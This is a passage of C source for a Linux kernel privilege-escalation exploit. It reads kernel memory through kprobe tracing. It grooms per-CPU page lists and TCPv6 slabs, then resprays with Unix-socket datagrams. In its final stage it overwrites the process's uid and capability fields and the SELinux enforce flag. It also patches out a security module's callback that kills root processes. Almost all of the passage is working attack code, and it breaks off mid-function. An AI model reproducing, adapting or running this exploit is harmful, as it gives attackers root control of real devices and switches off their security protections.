  n = read_cpu(g_cpu, c->buf, MAXBUF);
  n3 = last_order3_pfn(c->buf, n, &opfn);
  if (n3 <= 0 || opfn != c->hit_pfn) {
    printf("[x6] w %s respray mismatch n3=%d pfn=%#llx want=%#llx\n", name, n3,
           (unsigned long long)opfn, (unsigned long long)c->hit_pfn);
    return -1;
  }
  cfd = ch[c->t0][*c->child_i];
  if (cfd < 0) {
    printf("[x6] w %s no child left\n", name);
    return -1;
  }
  ch[c->t0][*c->child_i] = -1;
  (*c->child_i)++;
  g_stage = 650;
  close(cfd);
  printf("[x6] w %s target=%#llx amt=%#x child=%d done\n", name,
         (unsigned long long)target, amt, cfd);
  return 0;
}

#ifndef __NR_openat2
#define __NR_openat2 437
#endif
struct k_open_how {
  uint64_t flags, mode, resolve;
};

static int trace_clear_file(void) {
  int fd = open(TR "/trace", O_WRONLY | O_TRUNC | O_CLOEXEC);
  if (fd < 0)
    return -errno;
  close(fd);
  return 0;
}

static int kread_setup(void) {
  int r;
  wr(TR "/tracing_on", "0");
  wr(TR "/kprobe_events", "-:rd\n");
  r = wr(TR "/kprobe_events",
         "p:rd do_sys_openat2 p=$arg2 v=+0($arg2):x64\n");
  if (r) {
    printf("[rd] add probe failed rc=%d\n", r);
    return -1;
  }
  {
    char cmdbuf[192];
    char comm[64] = "xprobe32";
    FILE *cf = fopen("/proc/self/comm", "r");
    if (cf) {
      if (fgets(comm, sizeof(comm), cf)) {
        size_t cl = strlen(comm);
        while (cl && (comm[cl - 1] == '\n' || comm[cl - 1] == '\r'))
          comm[--cl] = 0;
      }
      fclose(cf);
    }
    if (!comm[0])
      snprintf(comm, sizeof(comm), "xprobe32");
    snprintf(cmdbuf, sizeof(cmdbuf), "comm == \"%s\"\n", comm);
    printf("[rd] filter_comm=%s\n", comm);
    r = wr(TR "/events/kprobes/rd/filter", cmdbuf);
  }
  printf("[rd] filter rc=%d\n", r);
  r = wr(TR "/events/kprobes/rd/enable", "1\n");
  if (r) {
    printf("[rd] enable failed rc=%d\n", r);
    return -1;
  }
  return 0;
}

static void kread_teardown(void) {
  wr(TR "/tracing_on", "0");
  wr(TR "/events/kprobes/rd/enable", "0\n");
  wr(TR "/kprobe_events", "-:rd\n");
  trace_clear_file();
}

static int kread_batch(const uint64_t *addrs, int n, uint64_t *vals) {
  char *buf;
  char sample[200] = "";
  ssize_t r, tot = 0;
  int fd, i, found = 0, seen[64];
  struct k_open_how how;
  if (n <= 0 || n > 64)
    return -1;
  for (i = 0; i < n; i++) {
    vals[i] = 0;
    seen[i] = 0;
  }
  wr(TR "/tracing_on", "0");
  trace_clear_file();
  wr(TR "/tracing_on", "1");
  memset(&how, 0, sizeof(how));
  how.flags = O_RDONLY;
  for (i = 0; i < n; i++) {
    long rr = syscall(__NR_openat2, AT_FDCWD, (const void *)(uintptr_t)addrs[i],
                      &how, sizeof(how));
    if (rr >= 0)
      close((int)rr);
  }
  wr(TR "/tracing_on", "0");
  buf = malloc(1u << 20);
  if (!buf)
    return -1;
  fd = open(TR "/trace", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    printf("[rd] open trace errno=%d\n", errno);
    free(buf);
    return -1;
  }
  while (tot < (ssize_t)((1u << 20) - 1)) {
    r = read(fd, buf + tot, (1u << 20) - 1 - (size_t)tot);
    if (r <= 0)
      break;
    tot += r;
  }
  close(fd);
  buf[tot] = 0;
  {
    char *p = buf;
    while ((p = strstr(p, " rd: ")) != NULL) {
      char *nl = strchr(p, '\n');
      char *pp = strstr(p, " p=0x");
      char *pv = strstr(p, " v=0x");
      if (!nl)
        nl = buf + tot;
      if (pp && pv && pp < nl && pv < nl && pv > pp) {
        uint64_t pa = strtoull(pp + 3, NULL, 16);
        uint64_t va = strtoull(pv + 3, NULL, 16);
        for (i = 0; i < n; i++) {
          if (addrs[i] == pa) {
            vals[i] = va;
            if (!seen[i]) {
              seen[i] = 1;
              found++;
            }
          }
        }
      }
      if (nl >= buf + tot)
        break;
      p = nl + 1;
    }
  }
  {
    char *sp = strstr(buf, " rd: ");
    if (sp) {
      size_t sl = 0;
      while (sl < sizeof(sample) - 1 && sp[sl] && sp[sl] != '\n') {
        sample[sl] = sp[sl];
        sl++;
      }
      sample[sl] = 0;
    }
  }
  free(buf);
  for (i = 0; i < n; i++) {
    if (!seen[i]) {
      printf("[rd] MISS addr=%#llx (n=%d found=%d bytes=%zd) sample='%s'\n",
             (unsigned long long)addrs[i], n, found, tot, sample);
      return -1;
    }
  }
  return 0;
}

static int kread64(uint64_t addr, uint64_t *v) {
  uint64_t a = addr, x = 0;
  if (kread_batch(&a, 1, &x) != 0)
    return -1;
  *v = x;
  return 0;
}

/* Redirect vr.ko's sys_exit callback (which reaps euid/fsuid==0 tasks) to
 * rsc_syscall_exit_hook.  Both functions have KCFI type 0x4877830c and live
 * in the same high-32-bit kernel/module region, so a single 32-bit atomic_sub
 * of the low dword is safe and does not create an invalid pointer. */
static int neutralize_vr_sys_exit(struct wctx *wc, uint64_t slide) {
  uint64_t tp = TP_SYS_EXIT_STATIC + slide;
  uint64_t funcs_field = tp + TP_SYS_EXIT_FUNCS_OFF;
  uint64_t rsc = RSC_SYSCALL_EXIT_HOOK_STATIC + slide;
  uint64_t funcs = 0, hashq = 0;
  int patched = 0, saw_rsc = 0, i;

  if (kread64(rsc - 4, &hashq) != 0) {
    printf("[vr] read rsc hook signature failed\n");
    return -1;
  }
  printf("[vr] rsc=%#llx hashprologue=%#llx\n", (unsigned long long)rsc,
         (unsigned long long)hashq);
  if ((uint32_t)hashq != 0x4877830cU || (hashq >> 32) != 0xd503233fU) {
    printf("[vr] unexpected rsc hook signature; refusing\n");
    return -1;
  }
  if (kread64(funcs_field, &funcs) != 0) {
    printf("[vr] read sys_exit funcs failed\n");
    return -1;
  }
  printf("[vr] tp=%#llx funcs=%#llx\n", (unsigned long long)tp,
         (unsigned long long)funcs);
  if (!is_kptr(funcs) || (funcs & 7ULL)) {
    printf("[vr] implausible funcs pointer; refusing\n");
    return -1;
  }
  for (i = 0; i < 32; i++) {
    uint64_t ent = funcs + (uint64_t)i * TP_FUNC_STRIDE;
    uint64_t fn = 0, code = 0;
    if (kread64(ent, &fn) != 0) {
      printf("[vr] entry[%d] read failed\n", i);
      return -1;
    }
    if (!fn) {
      printf("[vr] entry[%d] terminator\n", i);
      break;
    }
    printf("[vr] entry[%d] func=%#llx\n", i, (unsigned long long)fn);
    if (fn == rsc) {
      saw_rsc = 1;
      continue;
    }
    if (kread64(fn, &code) == 0 && code == VR_EXIT_HANDLER_QWORD) {
      uint32_t d = (uint32_t)fn - (uint32_t)rsc;
      if ((fn >> 32) != (rsc >> 32)) {
        printf("[vr] high32 mismatch fn=%#llx rsc=%#llx; refusing\n",
               (unsigned long long)fn, (unsigned long long)rsc);
        return -1;
      }
      printf("[vr] patch entry[%d] func=%#llx -> %#llx d=%#x\n", i,
             (unsigned long long)fn, (unsigned long long)rsc, d);
      if (d) {
        uint64_t nv = 0;
        int tries;
        if (do_wr(wc, ent, d, "vr-func-lo") != 0)
          return -1;
        for (tries = 0; tries < 100; tries++) {
          if (kread64(ent, &nv) == 0 && nv == rsc)
            break;
          usleep(5000);
        }
        printf("[vr] entry[%d] now=%#llx\n", i, (unsigned long long)nv);
        if (nv != rsc) {
          printf("[vr] patch verify failed\n");
          return -1;
        }
        patched++;
      }
    }
  }
  if (patched == 0) {
    if (saw_rsc) {
      printf("[vr] sys_exit killer already neutralized (rsc present)\n");
      return 0;
    }
    printf("[vr] sys_exit killer handler not found; refusing\n");
    return -1;
  }
  printf("[vr] neutralized vr sys_exit entries=%d\n", patched);
  return 0;
}

static uint64_t sfd[MAXT];
static uint64_t slab_base[MAXT];
static int slab_cnt[MAXT];
static int n_slab_base;

static int zone_pcp_count(int cpu, int *high) {
  FILE *f = fopen("/proc/zoneinfo", "r");
  char line[256];
  int cur = -1, in = 0, cnt = -1, hi = -1;
  if (!f)
    return -1;
  while (fgets(line, sizeof(line), f)) {
    int c;
    if (sscanf(line, " cpu: %d", &c) == 1) {
      cur = c;
      in = 0;
      continue;
    }
    if (cur != cpu)
      continue;
    if (sscanf(line, " count: %d", &c) == 1) {
      cnt = c;
      in = 1;
      continue;
    }
    if (in && sscanf(line, " high: %d", &c) == 1) {
      hi = c;
      break;
    }
  }
  fclose(f);
  if (high)
    *high = hi;
  return cnt;
}

#define PCP_ANON_PAGES 4096
#define PCP_RESET_PAGES 128
#define PCP_MAX_PIPES 24
#define PCP_PRE_PAIRS 32
#define PCP_PRE_MAX_DGRAMS 192

struct pcp_ballast {
  unsigned char *anon;
  size_t anon_pages, anon_touched;
  unsigned char *x6_reset;
  size_t x6_reset_pages, x6_reset_touched;
  unsigned char *reset_map;
  size_t reset_pages, reset_touched;
  int pipes[PCP_MAX_PIPES][2];
  int npipes;
  size_t pipe_pages;
  int reset_pipes[2][2];
  int nreset_pipes;
  size_t reset_pipe_pages;
  int pre_sv[PCP_PRE_PAIRS][2];
  int npre;
  size_t pre_dgrams;
};

static void *pcp_map_anon(size_t pages) {
  size_t len = pages * 4096;
  void *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (p == MAP_FAILED)
    return NULL;
  (void)madvise(p, len, MADV_NOHUGEPAGE);
  return p;
}

static int pcp_pipe_open(int fds[2]) {
  if (pipe2(fds, O_NONBLOCK | O_CLOEXEC))
    return -1;
  (void)fcntl(fds[1], F_SETPIPE_SZ, 1 << 20);
  return 0;
}

static size_t pcp_pipe_cap(int wfd) {
  long sz = fcntl(wfd, F_GETPIPE_SZ);
  size_t cap = 16;
  if (sz >= 4096) {
    cap = (size_t)sz / 4096;
    if (cap > 256)
      cap = 256;
  }
  if (!cap)
    cap = 1;
  return cap;
}

static size_t pcp_fill_pipe(int wfd, size_t max_pages) {
  unsigned char buf[4096];
  size_t n = 0;
  memset(buf, 0x41, sizeof(buf));
  while (n < max_pages) {
    ssize_t r;
    errno = 0;
    r = write(wfd, buf, sizeof(buf));
    if (r != (ssize_t)sizeof(buf))
      break;
    n++;
  }
  return n;
}

static struct pcp_ballast *pcp_ballast_init(void) {
  struct pcp_ballast *b = calloc(1, sizeof(*b));
  int i;
  if (!b)
    return NULL;
  b->anon_pages = PCP_ANON_PAGES;
  b->anon = pcp_map_anon(b->anon_pages);
  if (!b->anon)
    b->anon_pages = 0;
  b->x6_reset_pages = 512;
  b->x6_reset = pcp_map_anon(b->x6_reset_pages);
  if (!b->x6_reset)
    b->x6_reset_pages = 0;
  b->reset_pages = PCP_RESET_PAGES;
  b->reset_map = pcp_map_anon(b->reset_pages);
  if (!b->reset_map)
    b->reset_pages = 0;
  for (i = 0; i < PCP_PRE_PAIRS; i++)
    b->pre_sv[i][0] = b->pre_sv[i][1] = -1;
  for (i = 0; i < 2; i++) {
    int fd[2];
    if (pcp_pipe_open(fd))
      break;
    b->reset_pipes[b->nreset_pipes][0] = fd[0];
    b->reset_pipes[b->nreset_pipes][1] = fd[1];
    b->nreset_pipes++;
  }
  return b;
}

static size_t pcp_ballast_anon_touch(struct pcp_ballast *b, size_t want) {
  size_t end, i;
  volatile unsigned char *p;
  if (!b || !b->anon || b->anon_touched >= b->anon_pages)
    return 0;
  end = b->anon_touched + want;
  if (end > b->anon_pages)
    end = b->anon_pages;
  p = (volatile unsigned char *)b->anon;
  for (i = b->anon_touched; i < end; i++)
    p[i * 4096] = (unsigned char)(i + 1);
  i = end - b->anon_touched;
  b->anon_touched = end;
  return i;
}

/* close() of a trigger child can free order-0 pages and set pcp->free_factor.
 * Any order>0 free while free_factor != 0 drains the whole PCP list, breaking
 * the UDS recv/send order-3 LIFO respray.  Order-0 allocations from the PCP
 * halve free_factor; 32 fresh anon faults are enough to clear it and also
 * pull pcp->count down below high. */
static void pcp_x6_reset(struct pcp_ballast *b, int cpu, const char *tag) {
  int hi = -1, hi2 = -1;
  int c0 = zone_pcp_count(cpu, &hi);
  size_t got = 0;
  if (b && b->x6_reset && b->x6_reset_touched < b->x6_reset_pages) {
    volatile unsigned char *p = (volatile unsigned char *)b->x6_reset;
    size_t end = b->x6_reset_touched + 32;
    size_t i;
    if (end > b->x6_reset_pages)
      end = b->x6_reset_pages;
    for (i = b->x6_reset_touched; i < end; i++)
      p[i * 4096] = (unsigned char)(i + 1);
    got = end - b->x6_reset_touched;
    b->x6_reset_touched = end;
  }
  int c1 = zone_pcp_count(cpu, &hi2);
  printf("[x6] pcp-reset %s before=%d after=%d high=%d touched=%zu/%zu\n",
         tag, c0, c1, hi2, got,
         b ? b->x6_reset_touched : 0);
}

static size_t pcp_ballast_pipe_add(struct pcp_ballast *b, int max_new_pipes) {
  size_t added = 0;
  int made = 0;
  while (b && b->npipes < PCP_MAX_PIPES && made < max_new_pipes) {
    int fd[2];
    size_t got;
    if (pcp_pipe_open(fd))
      break;
    b->pipes[b->npipes][0] = fd[0];
    b->pipes[b->npipes][1] = fd[1];
    b->npipes++;
    got = pcp_fill_pipe(fd[1], pcp_pipe_cap(fd[1]));
    b->pipe_pages += got;
    added += got;
    made++;
    if (!got)
      break;
  }
  return added;
}

static int pcp_ballast_uds_add(struct pcp_ballast *b, const unsigned char *pl,
                               size_t len, int max_new, int max_pairs) {
  int added = 0, pairs = 0;
  while (b && pairs < max_pairs && b->npre < PCP_PRE_PAIRS &&
         added < max_new) {
    int fd[2], rcv = 1 << 22, snd = 1 << 22, sent = 0;
    if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, fd))
      break;
    setsockopt(fd[0], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
    setsockopt(fd[1], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
    setsockopt(fd[0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
    b->pre_sv[b->npre][0] = fd[0];
    b->pre_sv[b->npre][1] = fd[1];
    b->npre++;
    pairs++;
    while (sent < 64 && added < max_new) {
      ssize_t r = send(fd[0], pl, len, MSG_DONTWAIT);
      if (r != (ssize_t)len)
        break;
      sent++;
      added++;
      b->pre_dgrams++;
    }
  }
  return added;
}

/* Keep the slab-free path on the order-3 PCP LIFO path:
 * free_high in free_unref_page_commit() drains the whole PCP whenever
 * pcp->free_factor != 0 and an order>0 page is freed; an order-0 free
 * crossing pcp->high sets free_factor.  Lower the PCP count before closing
 * parents so close-time order-0 frees stay below high, and reset the
 * per-CPU list pointer state with real order-0 allocations on g_cpu. */
static void pcp_precondition(struct pcp_ballast *b, int cpu,
                             const unsigned char *pl) {
  int hi = -1;
  int c0 = zone_pcp_count(cpu, &hi);
  int c = c0, target, stall;
  if (c0 < 0 || hi <= 0) {
    printf("[r3] pcp pre unavailable count=%d high=%d\n", c0, hi);
    return;
  }
  target = hi / 4;
  if (target < 64)
    target = 64;
  if (target > 1024)
    target = 1024;
  if (!b) {
    printf("[r3] pcp pre skipped before=%d high=%d target=%d\n", c0, hi,
           target);
    return;
  }
  stall = 0;
  while (c > target && b->anon_touched < b->anon_pages) {
    int h2 = hi, c2;
    pcp_ballast_anon_touch(b, 256);
    c2 = zone_pcp_count(cpu, &h2);
    if (h2 > 0)
      hi = h2;
    if (c2 < 0)
      break;
    if (c2 < c)
      stall = 0;
    else
      stall++;
    c = c2;
    if (stall >= 2)
      break;
  }
  printf("[r3] pcp pre anon c=%d touched=%zu/%zu\n", c, b->anon_touched,
         b->anon_pages);
  stall = 0;
  while (c > target && b->npipes < PCP_MAX_PIPES) {
    size_t got = pcp_ballast_pipe_add(b, 2);
    int h2 = hi, c2;
    if (!got)
      break;
    c2 = zone_pcp_count(cpu, &h2);
    if (h2 > 0)
      hi = h2;
    if (c2 < 0)
      break;
    if (c2 < c)
      stall = 0;
    else
      stall++;
    c = c2;
    if (stall >= 2)
      break;
  }
  printf("[r3] pcp pre pipe c=%d pages=%zu pipes=%d\n", c, b->pipe_pages,
         b->npipes);
  stall = 0;
  if (c > target) {
    int got = pcp_ballast_uds_add(b, pl, UDS_LEN, 128, 24);
    int h2 = hi, c2 = zone_pcp_count(cpu, &h2);
    if (h2 > 0)
      hi = h2;
    if (c2 >= 0)
      c = c2;
    printf("[r3] pcp pre uds48 got=%d c=%d\n", got, c);
  }
  if (c > target) {
    int got = pcp_ballast_uds_add(b, pl, 24256, 64, 8);
    int h2 = hi, c2 = zone_pcp_count(cpu, &h2);
    if (h2 > 0)
      hi = h2;
    if (c2 >= 0)
      c = c2;
    printf("[r3] pcp pre uds24 got=%d c=%d\n", got, c);
  }
  {
    int h2 = hi;
    int cend = zone_pcp_count(cpu, &h2);
    if (h2 > 0)
      hi = h2;
    if (cend >= 0)
      c = cend;
  }
  printf("[r3] pcp pre target=%d before=%d after=%d high=%d "
         "anon=%zu/%zu pipe=%zu pre_uds=%zu\n",
         target, c0, c, hi, b->anon_touched, b->anon_pages, b->pipe_pages,
         b->pre_dgrams);
}

/* Must run immediately after close(parents), before RCU callbacks free the
 * order-3 slabs.  Every order-0 allocation through rmqueue_pcplist() halves
 * pcp->free_factor; >=8 calls zero the capped factor (max 6). */
static void pcp_post_close_reset(struct pcp_ballast *b, int cpu, int nslab) {
  int hi = -1, c;
  int i;
  size_t af = 0, pp = 0;
  if (b) {
    if (b->reset_map && b->reset_touched < b->reset_pages) {
      volatile unsigned char *p = (volatile unsigned char *)b->reset_map;
      for (i = (int)b->reset_touched; i < (int)b->reset_pages; i++)
        p[(size_t)i * 4096] = (unsigned char)(i + 1);
      af = b->reset_pages - b->reset_touched;
      b->reset_touched = b->reset_pages;
    }
    for (i = 0; i < b->nreset_pipes; i++) {
      size_t cap = pcp_pipe_cap(b->reset_pipes[i][1]);
      size_t got;
      if (cap > 32)
        cap = 32;
      got = pcp_fill_pipe(b->reset_pipes[i][1], cap);
      b->reset_pipe_pages += got;
      pp += got;
    }
  }
  c = zone_pcp_count(cpu, &hi);
  if (b && c >= 0 && hi > 0 && c + 8 * nslab + 256 > hi) {
    int stall = 0, before = c;
    while (c + 8 * nslab + 256 > hi && b->anon_touched < b->anon_pages) {
      int h2 = hi, c2;
      pcp_ballast_anon_touch(b, 512);
      c2 = zone_pcp_count(cpu, &h2);
      if (h2 > 0)
        hi = h2;
      if (c2 < 0)
        break;
      if (c2 < c)
        stall = 0;
      else
        stall++;
      c = c2;
      if (stall >= 2)
        break;
    }
    while (c + 8 * nslab + 256 > hi && b->npipes < PCP_MAX_PIPES) {
      size_t got = pcp_ballast_pipe_add(b, 2);
      int h2 = hi, c2;
      if (!got)
        break;
      c2 = zone_pcp_count(cpu, &h2);
      if (h2 > 0)
        hi = h2;
      if (c2 < 0)
        break;
      if (c2 < c)
        stall = 0;
      else
        stall++;
      c = c2;
      if (stall >= 2)
        break;
    }
    printf("[r3] pcp post-reset emergency before=%d after=%d high=%d\n", before,
           c, hi);
  }
  printf("[r3] pcp post-reset count=%d high=%d anon_faults=%zu pipe_pages=%zu\n",
         c, hi, af, pp);
}

static int do_r3(int ntrig, int nch, int ndgram) {
  unsigned char *buf = malloc(MAXBUF);
  struct kalloc_rec *ka = calloc(4096, sizeof(*ka));
  unsigned char *pl = calloc(1, UDS_LEN);
  uint64_t t6[4096];
  int made = 0, i, k, nsv = 0, j;
  int sv[256][2];
  uint64_t slide = 0, cred = 0;
  int hit_send = -1, hit_s = -1;
  uint64_t hit_pfn = 0, hit_va = 0;
  int hit_triggers = 0;
  long n;
  int a0 = 0, t0 = 0, s0 = 0, a1, t1, s1;
  struct pcp_ballast *pb = NULL;

  if (!buf || !ka || !pl || ntrig > MAXT || nch > 32 || ndgram > 256)
    return -1;
  for (i = 0; i < MAXT; i++) {
    par[i] = -1;
    for (k = 0; k < 32; k++)
      ch[i][k] = -1;
  }
  if (do_leak(&slide, &cred) == 0)
    printf("[r3] slide=%#llx cred=%#llx\n", (unsigned long long)slide,
           (unsigned long long)cred);
  else
    printf("[r3] leak FAILED\n");
  slab_tcpv6(&a0, &t0, &s0);
  printf("[r3] slab baseline active=%d total=%d slabs=%d\n", a0, t0, s0);

  /* creation: one trace window per trigger so the 3 TCPv6 allocs
   * (lfd, cfd, sfd) never overflow the ring; sfd[i] stays exact */
  ev_disable_all();
  ev_enable("kmem_cache_alloc");
  {
    int nt6_bad = 0;
    uint64_t t_create0 = now_ms();
    for (i = 0; i < ntrig; i++) {
      int n_ka, h = 0;
      uint64_t t3[4] = {0, 0, 0, 0};
      trace_begin();
      if (make_trigger_port((uint16_t)(20000 + i), &par[i], ch[i], nch)) {
        printf("[r3] trigger %d failed errno=%d\n", i, errno);
        break;
      }
      made++;
      trace_end();
      n = read_cpu(g_cpu, buf, MAXBUF);
      n_ka = scan_kalloc(buf, (size_t)n, g_me, ka, 4096);
      for (k = 0; k < n_ka && k < 4096; k++) {
        if (ka[k].req == TCPV6_REQ && ka[k].alloc == TCPV6_ALLOC) {
          if (h < 4)
            t3[h] = ka[k].ptr;
          h++;
        }
      }
      if (h == 3)
        sfd[i] = t3[2];
      else if (h > 3)
        sfd[i] = t3[3];
      else
        sfd[i] = 0;
      if (h != 3) {
        nt6_bad++;
        if (nt6_bad <= 10)
          printf("[r3] trig %d tcp6=%d (expect 3) raw=%ld\n", i, h, n);
      }
    }
    printf("[r3] made=%d bad_tcp6=%d create_ms=%llu\n", made, nt6_bad,
           (unsigned long long)(now_ms() - t_create0));
  }
  /* unique slab bases */
  n_slab_base = 0;
  for (i = 0; i < made; i++) {
    uint64_t base;
    if (!sfd[i])
      continue;
    base = sfd[i] & TCPV6_SLAB_MASK;
    for (j = 0; j < n_slab_base; j++)
      if (slab_base[j] == base)
        break;
    if (j == n_slab_base) {
      slab_base[n_slab_base] = base;
      slab_cnt[n_slab_base] = 0;
      n_slab_base++;
    }
    slab_cnt[j]++;
  }
  printf("[r3] slab_bases=%d (sfd=%d)\n", n_slab_base, made);
  for (j = 0; j < n_slab_base && j < 8; j++)
    printf("[r3] base[%d]=%#llx trigs=%d\n", j,
           (unsigned long long)slab_base[j], slab_cnt[j]);

  ev_disable_all();
  show_slab("created");

  /* create uds pairs before close */
  {
    int rcv = 1 << 22;
    for (i = 0; i < ndgram && i < 256; i++) {
      if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, sv[i]))
        break;
      setsockopt(sv[i][0], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
      nsv++;
    }
    printf("[r3] uds pairs=%d\n", nsv);
  }
  if (nsv == 0)
    return -1;

  pb = pcp_ballast_init();

  /* close all parents; trace mm_page_free/mm_page_alloc during async teardown
   */
  ev_disable_all();
  ev_enable("mm_page_free");
  pcp_precondition(pb, g_cpu, pl);
  {
    int hi = 0;
    int c0 = zone_pcp_count(g_cpu, &hi);
    printf("[r3] pcp cpu%d count_before_close=%d high=%d\n", g_cpu, c0, hi);
  }
  trace_begin();
  {
    uint64_t tc = now_ms();
    for (i = 0; i < made; i++) {
      if (par[i] >= 0) {
        close(par[i]);
        par[i] = -1;
      }
    }
    pcp_post_close_reset(pb, g_cpu, n_slab_base);
    printf("[r3] parents closed at ms=%llu\n", (unsigned long long)tc);
  }
  /* TCPv6 slab is SLAB_TYPESAFE_BY_RCU: discard_slab drops slabinfo at once,
   * but __free_pages runs later from an RCU callback.  Poll the trace for
   * order-3 mm_page_free events on our slab bases until they stop arriving. */
  {
    uint64_t tw = now_ms();
    unsigned char *seen = calloc(1, n_slab_base);
    int got = 0, quiet = 0, it;
    long last_n = -1;
    for (it = 0; it < 1000; it++) {
      long nn;
      int k2, newhits = 0;
      usleep(2000);
      nn = read_cpu(g_cpu, buf, MAXBUF);
      last_n = nn;
      for (k2 = 8; k2 + 32 <= (size_t)nn; k2 += 4) {
        uint64_t pfn = u64(buf, k2);
        uint32_t order = u32(buf, k2 + 8);
        uint16_t ty = u16(buf, k2 - 8);
        if (ty != 0x10f || order != 3 || pfn >= (1ULL << 26))
          continue;
        {
          uint64_t va = LIN_BASE + (pfn << 12);
          for (j = 0; j < n_slab_base; j++) {
            if (slab_base[j] == va && !seen[j]) {
              seen[j] = 1;
              got++;
              newhits++;
              if (got <= 5)
                printf("[r3] RCU-FREE pfn=%#llx pid=%u it=%d dt_ms=%llu\n",
                       (unsigned long long)pfn, u32(buf, k2 - 4), it,
                       (unsigned long long)(now_ms() - tw));
              break;
            }
          }
        }
      }
      if (newhits)
        quiet = 0;
      else
        quiet++;
      if (got > 0 && quiet >= 15)
        break;
    }
    printf("[r3] rcu-free trace matched=%d/%d dt_ms=%llu quiet=%d it=%d "
           "last_raw=%ld\n",
           got, n_slab_base, (unsigned long long)(now_ms() - tw), quiet, it,
           last_n);
    free(seen);
  }
  trace_end();
  {
    int hi = 0;
    int c1 = zone_pcp_count(g_cpu, &hi);
    printf("[r3] pcp cpu%d count_after_rcu=%d high=%d\n", g_cpu, c1, hi);
  }
  {
    int a2 = 0, t2 = 0, s2 = 0;
    slab_tcpv6(&a2, &t2, &s2);
    printf("[r3] slab after rcu active=%d total=%d slabs=%d\n", a2, t2, s2);
  }
  show_slab("parents-closed");

  /* spray: 1 dgram per pair, trace each send, match order=3 pfn to slab bases
   */
  ev_disable_all();
  ev_enable("mm_page_alloc");
  {
    int ok = 0, fail = 0, n3 = 0, printed = 0, nnear = 0;
    uint64_t pfn_min = ~0ULL, pfn_max = 0;
    uint32_t mt0 = 0xffffffff;
    uint32_t gfp0 = 0;
    for (i = 0; i < ndgram; i++) {
      int s = i % nsv;
      ssize_t r;
      trace_begin();
      r = send(sv[s][1], pl, UDS_LEN, MSG_DONTWAIT);
      trace_end();
      if (r != (ssize_t)UDS_LEN) {
        fail++;
        printf("[r3] send %d fail r=%zd errno=%d\n", i, r, errno);
        continue;
      }
      ok++;
      n = read_cpu(g_cpu, buf, MAXBUF);
      for (k = 8; k + 32 <= (size_t)n; k += 4) {
        uint64_t pfn;
        uint32_t order, mt;
        if (u32(buf, k - 4) != (uint32_t)g_me)
          continue;
        pfn = u64(buf, k);
        order = u32(buf, k + 8);
        if (pfn >= (1ULL << 26) || order > 4)
          continue;
        if (order != 3)
          continue;
        n3++;
        mt = u32(buf, k + 24);
        if (mt0 == 0xffffffff) {
          mt0 = mt;
          gfp0 = (uint32_t)u64(buf, k + 16);
          printf("[r3] first order3 event type=%#x pid=%u mt=%u gfp=%#x\n",
                 (unsigned)u16(buf, k - 8), g_me, mt, gfp0);
        }
        if (pfn < pfn_min)
          pfn_min = pfn;
        if (pfn > pfn_max)
          pfn_max = pfn;
        if (printed < 8) {
          printf("[r3] send %d order3 pfn=%#llx mt=%u\n", i,
                 (unsigned long long)pfn, mt);
          printed++;
        }
        {
          uint64_t va = LIN_BASE + (pfn << 12);
          for (j = 0; j < n_slab_base; j++) {
            if ((slab_base[j] >> 21) == (va >> 21))
              nnear++;
            if (slab_base[j] == va) {
              int cnt = 0;
              printf("[r3] HIT send=%d s=%d pfn=%#llx va=%#llx trigs=%d\n", i,
                     s, (unsigned long long)pfn, (unsigned long long)va,
                     slab_cnt[j]);
              if (hit_send < 0) {
                hit_send = i;
                hit_s = s;
                hit_pfn = pfn;
                hit_va = va;
                hit_triggers = slab_cnt[j];
              }
              for (cnt = 0; cnt < made; cnt++)
                if (sfd[cnt] && (sfd[cnt] & TCPV6_SLAB_MASK) == va)
                  printf("[r3]   trig[%d] sfd=%#llx slot=%llu\n", cnt,
                         (unsigned long long)sfd[cnt],
                         (unsigned long long)((sfd[cnt] & 0x7fff) / TCPV6_OBJ));
              break;
            }
          }
        }
      }
    }
    printf("[r3] spray ok=%d fail=%d order3_events=%d hit=%d pfn_min=%#llx "
           "pfn_max=%#llx near_2M=%d\n",
           ok, fail, n3, hit_send >= 0 ? 1 : 0, (unsigned long long)pfn_min,
           (unsigned long long)pfn_max, nnear);
  }

  /* ---------------- x6 exploit stage ---------------- */
  if (g_x6 && hit_send >= 0) {
    int ht[MAXT], nht = 0, t0;
    signal(SIGALRM, on_alrm);
    alarm(25);
    for (i = 0; i < made; i++)
      if (sfd[i] && (sfd[i] & TCPV6_SLAB_MASK) == hit_va)
        ht[nht++] = i;
    printf("[x6] hit_va=%#llx hit_s=%d nht=%d\n", (unsigned long long)hit_va,
           hit_s, nht);
    if (nht <= 0) {
      printf("[x6] no trigger on hit page\n");
    } else {
      struct wdesc {
        uint64_t off;
        uint32_t amt;
        int kind, idx;
        const char *name;
        uint64_t link;
      } ws[] = {
          {4, 2000, 0, 0, "uid", 0},
          {56, 1, 2, 2, "cap_effective_lo", 0},
          {60, 1, 2, 3, "cap_effective_hi", 0},
          {48, 1, 2, 0, "cap_permitted_lo", 0},
          {52, 1, 2, 1, "cap_permitted_hi", 0},
          {0, 1, 3, 0, "selinux_enforce", 0xffffffc00a4b31e0ULL},
      };
      int nw = (int)(sizeof(ws) / sizeof(ws[0])), wi, child_i = 0, rc = 0;
      unsigned char *rb = malloc(UDS_LEN);
      t0 = ht[0];
      dump_cred_status("before");
      for (wi = 0; wi < nw && rc == 0; wi++) {
        uint64_t target =
                     ws[wi].link ? (ws[wi].link + slide) : (cred + ws[wi].off),
                 opfn = 0;
        ssize_t rr;
        int tries, seen = 0;
        if (ws[wi].kind == 3) {
          FILE *ef = fopen("/sys/fs/selinux/enforce", "r");
          int ev = -1;
          if (ef) {
            char ec[8] = {0};
            if (fgets(ec, sizeof(ec), ef))
              ev = atoi(ec);
            fclose(ef);
          }
          if (ev == 0) {
            printf("[x6] already permissive, skip write %s\n", ws[wi].name);
            continue;
          }
        }
        pcp_x6_reset(pb, g_cpu, ws[wi].name);
        build_write_page(pl + FRAG_OFF, hit_va, slide, target, ws[wi].amt);
        trace_begin();
        rr = recv(sv[hit_s][0], rb, UDS_LEN, 0);
        trace_end();
